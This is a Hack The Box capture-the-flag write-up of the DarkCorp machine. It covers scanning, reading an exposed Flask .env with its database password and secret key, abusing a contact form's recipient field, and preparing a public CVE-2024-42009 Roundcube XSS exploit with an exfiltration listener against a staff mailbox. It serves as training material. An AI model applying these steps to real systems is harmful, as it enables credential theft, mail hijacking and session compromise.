---
title: "DarkCorp"
date: 12-20-2026
excerpt: Hack The Box - Insane
cover: ../uploads/cover_darkcorp.jpg
tags: CVE-2024-42009, PostgreSQL SQL Injection to RCE, ADCS ESC8, Shadow Credentials
---


Welcome back to another machine walkthrough! Today, we'll be exploring **DarkCorp**, a retired Insane-difficulty machine from Hack The Box. This machine is particularly worth documenting because of its complexity and the way it simulates a realistic corporate environment. Unlike machines that rely on a straightforward exploitation path, DarkCorp requires chaining multiple vulnerabilities, understanding different authentication mechanisms, and carefully enumerating the infrastructure to uncover opportunities for lateral movement and privilege escalation.

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FiJuf2Qx9CyifO3sVlBFZ%252Fhalloween-scene-illustration-anime-style_23-2151794288.avif%3Falt%3Dmedia%26token%3D27e5857d-5192-420f-9e1a-924e94b98a8a&width=768&dpr=3&quality=100&sign=e56858a7b750a16e94753549766e6843&sv=3)

Throughout this writeup, I'll walk you through my journey from the initial foothold to complete domain compromise, covering the techniques, tools, and methodologies involved at each stage. We'll encounter various attack vectors, including web application exploitation, PostgreSQL abuse, credential harvesting, network pivoting, NTLM relay, Kerberos attacks, DPAPI exploitation, and Active Directory privilege escalation. Beyond simply obtaining access, this machine provides valuable insights into how seemingly isolated misconfigurations can be chained together to compromise an entire enterprise environment. So, without further ado, let's get this shi!

### 1. Reconnaissance

Every engagement starts with mapping the attack surface. Before touching any application logic, the goal here is simply to find out what is listening on the target and what each service is, so that the rest of the enumeration can be prioritized sensibly.

#### 1.1 Initial Port Scan with Nmap

The engagement begins with a full-aggression Nmap scan (`-A` for OS/service/version detection and default script scanning, `-T5` for the fastest timing template) against the single IP address provided for the box.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nmap -A -T5 10.129.232.7  
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-18 21:52 -0500
Nmap scan report for 10.129.232.7
Host is up (0.16s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0)
| ssh-hostkey: 
|   256 33:41:ed:0a:a5:1a:86:d0:cc:2a:a6:2b:8d:8d:b2:ad (ECDSA)
|_  256 04:ad:7e:ba:11:0e:e0:fb:d0:80:d3:24:c2:3e:2c:c5 (ED25519)
80/tcp open  http    nginx 1.22.1
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: nginx/1.22.1
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|10|11|2012 (88%)
OS CPE: cpe:/o:microsoft:windows_server_2022 cpe:/o:microsoft:windows_10 cpe:/o:microsoft:windows_11 cpe:/o:microsoft:windows_server_2012:r2
Aggressive OS guesses: Microsoft Windows Server 2022 (88%), Microsoft Windows 10 1703 or Windows 11 21H2 - 23H2 (85%), Microsoft Windows Server 2012 R2 (85%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   261.85 ms 10.10.14.1
2   261.98 ms 10.129.232.7

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 25.02 seconds
```

Nmap's OS fingerprint is contradictory on purpose here — the TCP/IP stack guesses "Windows," while the `Service Info` line correctly reports a Linux kernel. This mismatch is actually an early hint about the machine's real architecture: the publicly reachable host we are scanning is a **Linux jump/edge box** (it later turns out to be `drip`, a Debian 12 mail server), while the "Windows" scent Nmap is picking up on is really the **two hops of network distance** reported in the traceroute — meaning there is at least one more machine behind this one that we cannot see directly yet. Only two services are confirmed open: `SSH` on port 22 and an `HTTP` web server on port 80, powered by `nginx 1.22.1`. With such a small attack surface, the web application on port 80 is the obvious next target.

#### 1.2 First Look at the Web Application

Visiting the IP address directly in a browser immediately triggers an HTTP redirect to a hostname rather than an IP, which is a strong indicator that the application performs virtual-host (vhost) based routing and will not render correctly without the proper `Host` header.

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FqiCFcdimWGBdmr5xhPCO%252FPasted%2520image%252020261218215843.png%3Falt%3Dmedia%26token%3D77a32e43-399e-407a-afee-8ef06135a79c&width=768&dpr=3&quality=100&sign=09355c4b48bdc6f6bfed96ec2e36f1dd&sv=3)

The redirect points to `drip.htb`, so that hostname is added to the local resolver configuration (`/etc/hosts`) to point at the target's IP address. This step is mandatory for any HTB (or generally vhost-driven) box: without the hostname mapping, every subsequent request would hit the default/catch-all vhost instead of the real application.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ sudo cat /etc/hosts                                                          
10.129.232.7    drip.htb
```

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252Fs2S8oanNTrpVCNui0H0x%252FPasted%2520image%252020261218220255.png%3Falt%3Dmedia%26token%3Da35bdc19-a55a-4185-8062-7935ca6f95eb&width=768&dpr=3&quality=100&sign=4510b820ce01e86d4854416acb7bc5e8&sv=3)

#### 1.3 Technology Fingerprinting with WhatWeb

With the hostname resolving correctly, `whatweb` is used to passively fingerprint the frameworks, libraries, and server software the application is built on. This is a fast, low-noise way to build a shortlist of "interesting" technologies before committing to heavier enumeration.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ whatweb http://drip.htb/
http://drip.htb/ [302 Found] Country[RESERVED][ZZ], HTML5, HTTPServer[nginx/1.22.1], IP[10.129.232.7], RedirectLocation[index], Title[Redirecting...], nginx[1.22.1]
http://drip.htb/index [200 OK] Bootstrap, Country[RESERVED][ZZ], Email[example@company.com,support@drip.htb], HTML5, HTTPServer[nginx/1.22.1], IP[10.129.232.7], PoweredBy[Roundcube], Script, Title[DripMail], nginx[1.22.1]
```

This single scan is extremely valuable: it confirms the **Nginx 1.22.1** reverse proxy already seen by Nmap, reveals the branding of the application ("DripMail"), surfaces a contact address (`support@drip.htb`), and — most importantly — flags `PoweredBy[Roundcube]`. Roundcube is a well-known open-source webmail client, and because webmail clients render attacker-influenced HTML/email content for authenticated users, they are a historically rich source of stored Cross-Site Scripting (XSS) vulnerabilities. This detail is filed away for deeper investigation once credentials are available.

#### 1.4 Content Discovery with Feroxbuster

Next, directory/content discovery is run against the root of the site to enumerate reachable endpoints that are not linked from the homepage.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ feroxbuster --url http://drip.htb -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -s 200 -t 200
                                                                                             
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://drip.htb/
 🚩  In-Scope Url          │ drip.htb
 🚀  Threads               │ 200
 📖  Wordlist              │ /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 👌  Status Codes          │ [200]
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
 🎉  New Version Available │ https://github.com/epi052/feroxbuster/releases/latest
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
...
200      GET        1l     1974w    20360c http://drip.htb/index
200      GET        1l      237w     4362c http://drip.htb/register
```

The scan returns only two endpoints that reply with a `200 OK`: `/index`, the homepage already seen, and `/register`, which immediately tells us the application supports self-service account creation. Being able to register our own account is significant — it means we can become an authenticated user of this webmail platform without needing to steal or guess credentials first.

#### 1.5 Manual Website Walkthrough

With both the homepage and the registration page confirmed, the site is browsed manually to understand its structure and functionality before any exploitation is attempted.

Scrolling down the homepage (the same page captured in the very first screenshot of this report) reveals another in-page section/endpoint, `/contact`, which exposes a contact form:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252Fwn9CPs5TxKTkjGa61REh%252FPasted%2520image%252020261218221947.png%3Falt%3Dmedia%26token%3D80b71170-c2f1-46fe-9a0f-fad2b1129716&width=768&dpr=3&quality=100&sign=2d893c653e300dc7dacbb02610cbf324&sv=3)

Clicking the **Sign up** link on the homepage routes to the `/register` endpoint identified by feroxbuster:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252F0gxjtgWci7sUbtkC1K3z%252FPasted%2520image%252020261218222056.png%3Falt%3Dmedia%26token%3D2845c22d-778b-4083-91d5-a81d4a2eb5c3&width=768&dpr=3&quality=100&sign=5330deff7ba12b281412f799ec84e720&sv=3)

An account is registered using an arbitrary email/username under the `drip.htb` domain, in order to have valid credentials to test the webmail login with:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FLHBwLj5HpHewaCCOw1qP%252FPasted%2520image%252020261218222421.png%3Falt%3Dmedia%26token%3D9340f83d-5de4-4774-beaa-748df84cffab&width=768&dpr=3&quality=100&sign=6aa752591a5aa6be8a25fa2035c42c75&sv=3)

With the account created, the next logical step is to attempt to sign in and see where those credentials are actually accepted:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FrtIvYPyX349nZRgL1V68%252FPasted%2520image%252020261218222451.png%3Falt%3Dmedia%26token%3D5fbe53a0-85b6-4f07-a0be-39fb9ecdd3d4&width=768&dpr=3&quality=100&sign=34528496500bbc5b1db6a2ddcab6f163&sv=3)

Signing in with the freshly registered account surfaces a second virtual host, `mail.drip.htb` — this is the actual Roundcube webmail interface the registration process is tied to. That hostname is added to `/etc/hosts` as well, alongside the first one:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FmyxBfdch9oMB5lj5iimB%252FPasted%2520image%252020261218222701.png%3Falt%3Dmedia%26token%3D3b0f4e1e-44ce-4a31-badb-b05aaaa8c8d3&width=768&dpr=3&quality=100&sign=035cf5e8a055634bddff7fbfe84f71af&sv=3)

This confirms what `whatweb` had already hinted at: the backend is indeed **Roundcube**, and our newly created account can be used to log into it directly:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FxXtttDDaDXkA3MYhxRbf%252FPasted%2520image%252020261218222952.png%3Falt%3Dmedia%26token%3D2746f873-01e5-4311-a9f8-92ec16e9bb85&width=768&dpr=3&quality=100&sign=7ded8c065506236f917d06c69a0b8f49&sv=3)

The login succeeds and the Roundcube inbox loads normally:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252F1DKqVABBlLX9sF9IduUe%252FPasted%2520image%252020261218223141.png%3Falt%3Dmedia%26token%3Dff89a315-3674-4232-88fe-54aa40e9acc7&width=768&dpr=3&quality=100&sign=9aaf9a3008d0b7ce6aaff4aa76be1994&sv=3)

### 2. Gaining a Foothold in Roundcube Webmail

#### 2.1 Identifying the Roundcube Version

Before looking for a vulnerability, it is necessary to confirm the exact version of Roundcube in use, since XSS and RCE vulnerabilities in Roundcube have historically been version-specific and frequently patched. While poking around the authenticated interface, the version string is found:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FaFVsGTXrFMmmyCDCpNjD%252FPasted%2520image%252020261218223437.png%3Falt%3Dmedia%26token%3D911768f1-463b-4073-9521-4dafb7ca6e99&width=768&dpr=3&quality=100&sign=6e3464fa6a5c65d716edc538aa228c4c&sv=3)

Navigating to the **About** section in Roundcube's left-hand menu confirms the installed release is **Roundcube Webmail version 1.6.7**. Pinning down this exact version number is the single most important piece of information gathered so far, because it allows a targeted search for known CVEs rather than blindly guessing at exploits.

#### 2.2 CVE-2024-42009 — Persistent XSS via `message_body()`

Based on prior experience with Roundcube engagements, this version range is recognized as vulnerable to `CVE-2024-42009`, a stored Cross-Site Scripting vulnerability that is especially dangerous because it requires zero interaction from the victim beyond simply opening a malicious email in HTML view.

> **CVE-2024-42009** is a persistent Cross-Site Scripting vulnerability in the function `message_body()` of `program/actions/mail/show.php` in Roundcube Webmail (affecting versions up to 1.5.7, and 1.6.0 through 1.6.7). An attacker can embed malicious JavaScript inside the body of an email that, once opened in HTML mode by an authenticated victim, is executed in the context of that victim's session. This allows exfiltration of session cookies, theft or sending of mail on the victim's behalf, and access to sensitive data such as contacts and message history. Exploitation requires nothing more than the victim viewing the malicious message — no clicks, no downloads. A typical payload abuses an `<img>` tag's `onerror` attribute to silently beacon the victim's session data back to an attacker-controlled listener. The issue is fixed in Roundcube 1.6.8 / 1.5.8, or can be mitigated by disabling HTML rendering of email and strengthening HTML sanitization.

Because this vulnerability triggers on message *viewing* rather than message *sending*, the natural way to weaponize it is to get a target user to open a crafted email while authenticated — which, conveniently, is exactly what the registration form lets us test next.

#### 2.3 Probing the `root` Username

Before committing to the CVE, one more avenue is tested: whether the registration endpoint treats certain usernames specially. Specifically, registering with the username `root` is attempted, to see whether privileged or reserved usernames are rejected, or whether doing so grants any additional visibility.

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FVha4a6t0zpthvtffD8Dw%252FPasted%2520image%252020261218230637.png%3Falt%3Dmedia%26token%3D8dc3502f-f6f4-4074-b79f-bfe4087e9e4c&width=768&dpr=3&quality=100&sign=c6cb5d91d2daf62ee387cae1a0a077b1&sv=3)

The registration succeeds without restriction — we are now, for all practical purposes, `root@drip.htb` from the mail system's point of view. This username choice later turns out to be more than cosmetic.

#### 2.4 Harvesting Usernames from an Automated Cron Notification

A few minutes after registering as `root`, an additional, unsolicited email arrives in that inbox — sent automatically by `root@drip.htb` — which appears to be a notification generated by a scheduled mailbox-cleanup cron job on the backend.

Buried inside the body of that message are two filesystem paths that leak the existence of two more local/mail users:

* **/var/mail/ebelford/dovecot**
* **/var/mail/support/dovecot**

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252F4wo0ygdS46T5bdA77ktd%252FPasted%2520image%252020261218230811.png%3Falt%3Dmedia%26token%3Dd6eac0ff-1401-43db-95bf-dc8541814353&width=768&dpr=3&quality=100&sign=2d1c538644fea1becdcab4cae43977eb&sv=3)

This is a textbook example of **information disclosure through automated system notifications**: the cron job was clearly not designed with security review in mind, and it leaks internal filesystem paths — and therefore real usernames (`ebelford`, `support`) — to anyone who happens to control the `root@drip.htb` mailbox, simply by virtue of the notification's own naming scheme.

#### 2.5 A New Internal Vhost Appears in the Message Headers

Continuing to dig, the full headers of a separate message received in Roundcube are inspected (via the usual "View Source" / headers option):

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FNGpcSSPBmaktrvSvINeN%252FPasted%2520image%252020261218230928.png%3Falt%3Dmedia%26token%3D44486747-6fac-4fdf-a8b8-3aad4ed7a197&width=768&dpr=3&quality=100&sign=886b2de4758af3832a6e3982e0f54698&sv=3)

Buried in the routing/`Received` header chain is a previously unseen internal hostname: `drip.darkcorp.htb`. This is the first concrete evidence that `drip.htb` is only the externally facing edge of a larger environment — `darkcorp.htb` — and it is immediately added to `/etc/hosts` for further investigation.

### 3. Enumerating the Internal Vhost `drip.darkcorp.htb`

#### 3.1 Content Discovery on the New Vhost

With `drip.darkcorp.htb` resolving locally, the same content-discovery approach used earlier is repeated against this new virtual host, this time without restricting to a single status code, since internal applications often respond with redirects (`301`) for valid directories.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ feroxbuster --url http://drip.darkcorp.htb -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -t 200       
                                                                                               
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://drip.darkcorp.htb/
 🚩  In-Scope Url          │ drip.darkcorp.htb
 🚀  Threads               │ 200
 📖  Wordlist              │ /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
 🎉  New Version Available │ https://github.com/epi052/feroxbuster/releases/latest
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET        7l       11w      153c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET        1l        5w       64c http://drip.darkcorp.htb/
301      GET        7l       11w      169c http://drip.darkcorp.htb/dashboard => http://drip.darkcorp.htb/dashboard/
301      GET        7l       11w      169c http://drip.darkcorp.htb/dashboard/media => http://drip.darkcorp.htb/dashboard/media/
301      GET        7l       11w      169c http://drip.darkcorp.htb/dashboard/apps => http://drip.darkcorp.htb/dashboard/apps/
301      GET        7l       11w      169c http://drip.darkcorp.htb/dashboard/apps/templates => http://drip.darkcorp.htb/dashboard/apps/templates/
301      GET        7l       11w      169c http://drip.darkcorp.htb/dashboard/apps/home => http://drip.darkcorp.htb/dashboard/apps/home/
301      GET        7l       11w      169c http://drip.darkcorp.htb/dashboard/apps/templates/includes => http://drip.darkcorp.htb/dashboard/apps/templates/includes/
301      GET        7l       11w      169c http://drip.darkcorp.htb/dashboard/apps/templates/home => http://drip.darkcorp.htb/dashboard/apps/templates/home/
301      GET        7l       11w      169c http://drip.darkcorp.htb/dashboard/apps/templates/accounts => http://drip.darkcorp.htb/dashboard/apps/templates/accounts/
```

A `/dashboard/` directory stands out immediately, with a tree of internal paths underneath it (`apps`, `media`, `templates`, etc.) that strongly resemble the folder layout of a Python Flask application built on a common admin-dashboard template.

#### 3.2 Deeper Enumeration with Dirsearch

To dig further into `/dashboard/` specifically — including file extensions feroxbuster's wordlist might not have targeted — `dirsearch` is run focused on that path, with common web-application extensions enabled.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ dirsearch -u 'http://drip.darkcorp.htb/dashboard/' -t 100            

  _|. _ _  _  _  _ _|_    v0.4.4                                                                       
 (_||| _) (/_(_|| (_| )                                                                                
                                                                                                       
Extensions: php, asp, aspx, jsp, html, htm | HTTP method: GET | Threads: 100 | Wordlist size: 12295

Target: http://drip.darkcorp.htb/

[23:15:16] Scanning: dashboard/                                                                        
[23:15:18] 200 -   796B - /dashboard/.env                                   
[23:15:21] 301 -   169B - /dashboard/__pycache__  ->  http://drip.darkcorp.htb/dashboard/__pycache__/
[23:15:27] 301 -   169B - /dashboard/apps  ->  http://drip.darkcorp.htb/dashboard/apps/
[23:15:27] 403 -   555B - /dashboard/apps/__pycache__/                      
[23:15:27] 403 -   555B - /dashboard/apps/
[23:15:34] 301 -   169B - /dashboard/media  ->  http://drip.darkcorp.htb/dashboard/media/
[23:15:34] 403 -   555B - /dashboard/media/                                 
[23:15:36] 200 -   330B - /dashboard/requirements.txt                       
                                                                             
Task Completed             
```

This single scan is a goldmine: `__pycache__` confirms the Python/Flask assumption, `requirements.txt` would reveal the exact dependency versions if needed, and — critically — a bare `.env` file is directly reachable and returns `200 OK`. Environment files of this kind routinely contain database credentials, secret keys, and mail server settings, so retrieving it is the obvious next move.

#### 3.3 Dumping the Flask `.env` File

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ curl -s 'http://drip.darkcorp.htb/dashboard/.env'
# True for development, False for production
DEBUG=False

# Flask ENV
FLASK_APP=run.py
FLASK_ENV=development

# If not provided, a random one is generated 
# SECRET_KEY=<YOUR_SUPER_KEY_HERE>

# Used for CDN (in production)
# No Slash at the end
ASSETS_ROOT=/static/assets

# If DB credentials (if NOT provided, or wrong values SQLite is used) 
DB_ENGINE=postgresql
DB_HOST=localhost
DB_NAME=dripmail
DB_USERNAME=dripmail_dba
DB_PASS=2Qa2SsBkQvsc
DB_PORT=5432

SQLALCHEMY_DATABASE_URI = 'postgresql://dripmail_dba:2Qa2SsBkQvsc@localhost/dripmail'
SQLALCHEMY_TRACK_MODIFICATIONS = True
SECRET_KEY = 'GCqtvsJtexx5B7xHNVxVj0y2X0m10jq'
MAIL_SERVER = 'drip.htb'
MAIL_PORT = 25
MAIL_USE_TLS = False
MAIL_USE_SSL = False
MAIL_USERNAME = None
MAIL_PASSWORD = None
MAIL_DEFAULT_SENDER = 'support@drip.htb'
```

This confirms that the backend database engine is **PostgreSQL**, running on `localhost` (meaning it is almost certainly bound only to the loopback interface and not directly reachable from outside), and discloses the full connection string for the `dripmail` database, including the `dripmail_dba` username and its password. This is useful context, but on its own it does not yet grant network access to the database — localhost-bound services require either an application-level injection point or local code execution to reach. At this point that still needs to be found.

### 4. Abusing the Contact Form to Hijack Mail Delivery

With the `.env` lead temporarily stalled, the earlier reconnaissance is revisited. Going back over the initial homepage walkthrough, the `/contact` form on `drip.htb` had not actually been tested yet — only observed — so it becomes the next target.

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FlDy3etvwUufyK54Fvmje%252FPasted%2520image%252020261218232031.png%3Falt%3Dmedia%26token%3D42908d14-9599-4891-932e-c0205563d540&width=768&dpr=3&quality=100&sign=f221f57a7834687c4c2114dd3e76497b&sv=3)

#### 4.1 Intercepting the Contact Form Submission

Submitting the form with the previously registered test account produces only a generic "message sent successfully" confirmation in the browser, which gives no insight into what happens server-side. To see the real request, the submission is intercepted with Burp Suite.

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FSpo1BNB8UQxFEtkSiiGa%252FPasted%2520image%252020261218232511.png%3Falt%3Dmedia%26token%3Dc98d5e95-b063-4e3c-8953-d9c6f1154fc7&width=768&dpr=3&quality=100&sign=f3eac74cb87f26f0ba0103243ad51a71&sv=3)

The intercepted request confirms the form submits via **HTTP POST** with three expected fields — `name`, `email`, and `message` — but also includes a fourth, unexpected hidden parameter: `recipient`, whose default value is `support@drip.htb`. The presence of a client-controllable (or at least client-visible) `recipient` field immediately raises the question of whether the server actually trusts and uses this value when deciding where to deliver the message, rather than hardcoding it. If so, this would effectively function as an **arbitrary mail-redirection / mail relay primitive** — letting us redirect any message, including ones addressed to other staff members, straight into a mailbox we control.

#### 4.2 Confirming Arbitrary Recipient Redirection

To test this theory, the intercepted request is modified so that `recipient` is replaced with an address inside our own mailbox (`kuroshiro@drip.htb`) instead of the default `support@drip.htb`, and the modified request is forwarded.

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FaH1scrdFkQRfgAsI0hEp%252FPasted%2520image%252020261218233358.png%3Falt%3Dmedia%26token%3D6914a17f-f6ef-452b-82b7-6f8e84d45da4&width=768&dpr=3&quality=100&sign=694ee21a62a1421557be2aff43c965ea&sv=3)

The Roundcube inbox for `kuroshiro` is then watched for the incoming message:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FtKMNQ1uVpgPKkoS7IA9h%252FPasted%2520image%252020261218233459.png%3Falt%3Dmedia%26token%3Db036e7f1-f696-4d46-b9fb-490832b5e6d1&width=768&dpr=3&quality=100&sign=15d685df98fed15b4d928b211f98ddad&sv=3)

The email arrives — confirming the vulnerability. The contact form's backend blindly trusts the client-supplied `recipient` parameter, meaning any message sent through it can be redirected anywhere we choose, including to a mailbox under our control, regardless of who it was originally addressed to.

#### 4.3 Discovering the Security Engineer's Mailbox

Scrolling to the very bottom of the redirected message reveals another disclosed identity:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FLi40HhqAVEMxFOhrR2lE%252FPasted%2520image%252020261218233608.png%3Falt%3Dmedia%26token%3D9b6b8e98-4507-4a8c-9b8f-ffdad0daf4cc&width=768&dpr=3&quality=100&sign=098c4a5f632e6454de8171e7e177ab29&sv=3)

The original message (the one originally destined for `support@drip.htb`, which we ourselves triggered and then redirected to our own inbox) contains the following boilerplate footer:

> If you think you received a "phishing" email, forward the full message to our security engineer at `bcase@drip.htb`.

This is a significant find: `bcase@drip.htb` is now identified as a named, real staff mailbox — and, as a "security engineer," almost certainly an authenticated Roundcube user who regularly reviews incoming/forwarded mail. Combined with the still-unused `CVE-2024-42009` stored XSS in Roundcube, `bcase` becomes the ideal target for a phishing-style attack: if we can get a crafted email delivered to and opened by this mailbox, the XSS can be used to steal that user's live session and exfiltrate their mail.

### 5. Weaponizing CVE-2024-42009 Against `bcase@drip.htb`

#### 5.1 Running the Public PoC

With a confirmed target mailbox and a confirmed vulnerability, the publicly available proof-of-concept for `CVE-2024-42009` is retrieved from this [repository](https://github.com/Bhanunamikaze/CVE-2024-42009) in order to actually carry out the exploitation.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp/CVE-2024-42009]
└─$ python3 exploit.py
usage: exploit.py [-h] -fu FROM_USER -tu TO_USER -u TARGET_URL -ip SERVER_IP
                  -p SERVER_PORT
exploit.py: error: the following arguments are required: -fu/--from-user, -tu/--to-user, -u/--target-url, -ip/--server-ip, -p/--server-port
```

The tool's usage output makes its mechanics clear: it needs a sending address (`-fu`), the victim/recipient address (`-tu`), the target application URL that will actually deliver the crafted email (`-u`), and a listener IP/port (`-ip`/`-p`) where the exfiltrated content — the victim's rendered email body, captured via the XSS payload — will be sent back to us.

